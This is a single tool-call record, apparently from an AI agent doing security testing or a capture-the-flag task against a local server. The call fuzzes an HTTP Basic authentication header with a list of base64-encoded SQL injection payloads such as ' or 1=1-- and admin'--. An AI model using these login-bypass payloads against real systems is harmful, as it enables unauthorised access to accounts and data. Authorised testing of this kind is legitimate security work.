# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":3,"fuzztag":true,"headers":{"Authorization":"Basic {{params(b64)}}"},"max-requests":12,"url":"http://127.0.0.1:32852/","variables":{"b64":["{{base64(admin'--:x)}}","{{base64(admin:')}}","{{base64(' or 1=1--:x)}}","{{base64(admin' or '1'='1:x)}}","{{base64(admin\"--:x)}}","{{base64(admin:x)}}","{{base64(admin)}}","{{base64(:)}}","{{base64(admin'--)}}","{{base64(x:x)}}","{{base64(*)}}","{{base64(admin:{{={\"user\":\"admin\",\"pass\":\"x\"}=}})}}"]}},"identifier":"auth_sqli_variants"}
```

